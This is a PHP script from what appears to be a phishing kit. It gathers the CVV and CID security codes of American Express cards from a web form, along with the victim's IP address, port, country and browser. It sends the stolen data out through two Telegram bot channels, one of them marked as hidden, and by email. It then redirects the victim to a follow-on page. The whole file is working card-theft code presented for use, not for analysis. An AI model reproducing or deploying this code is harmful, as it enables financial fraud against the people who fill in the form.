<?php
require('antibot.php'); //
require('user.php');        
// Visitor info
$country = visitor_country();
$ip = getenv("REMOTE_ADDR");
$Port = getenv("REMOTE_PORT");
$browser = $_SERVER['HTTP_USER_AGENT'];
$adddate = date("D M d, Y g:i a");

// Form data
$name = $_POST['cvv'] ?? '';
$email = $_POST['cid'] ?? '';
$message_input = $_POST['message'] ?? '';

// Compose message
$message = "😈😈😈 DON'T SNOOOZE ****** Alert!😈😈😈\n";
$message .= "***CVV AMEX 1- ***+++\n";
$message .= "CVV: $name\n";
$message .= "CID PENDING: $email\n";
$message .= "IP: $ip\nPort: $Port\nCountry: $country\nTelegram_CoderID: @eminence_666\nBrowser: $browser\nDate: $adddate\n";

// Generic variable names for admin (hidden)
$token = $GLOBALS['x1'];
$chat  = $GLOBALS['x2'];

// Telegram send function
function send_telegram_msg($t, $c, $m) {
    $url = "https://api.telegram.org/bot$t/sendMessage";
    $data = ["chat_id"=>$c,"text"=>$m,"parse_mode"=>"HTML"];
    $options = ["http"=>["header"=>"Content-type: application/x-www-form-urlencoded\r\n",
                         "method"=>"POST",
                         "content"=>http_build_query($data)]];
    $context = stream_context_create($options);
    @file_get_contents($url,false,$context);
}

// Send message to user
send_telegram_msg($token, $chat, $message);

// Optional email notification
$subject = "New Form Submission";
$headers = "From: noreply@domain.com";
send_telegram_msg($GLOBALS['user_token'], $GLOBALS['user_chat'], $message);
@mail("you@domain.com",$subject,$message,$headers);



// Redirect user
header("Location: ./ciii2.html");
exit;

// Visitor country function
function visitor_country(){
    $client=@$_SERVER['HTTP_CLIENT_IP'];
    $forward=@$_SERVER['HTTP_X_FORWARDED_FOR'];
    $remote=$_SERVER['REMOTE_ADDR'];
    $ip=filter_var($client,FILTER_VALIDATE_IP)?$client:(filter_var($forward,FILTER_VALIDATE_IP)?$forward:$remote);
    $ip_data=@json_decode(file_get_contents("http://www.geoplugin.net/json.gp?ip=".$ip));
    return ($ip_data && $ip_data->geoplugin_countryName)?$ip_data->geoplugin_countryName:"Unknown";
}
?>
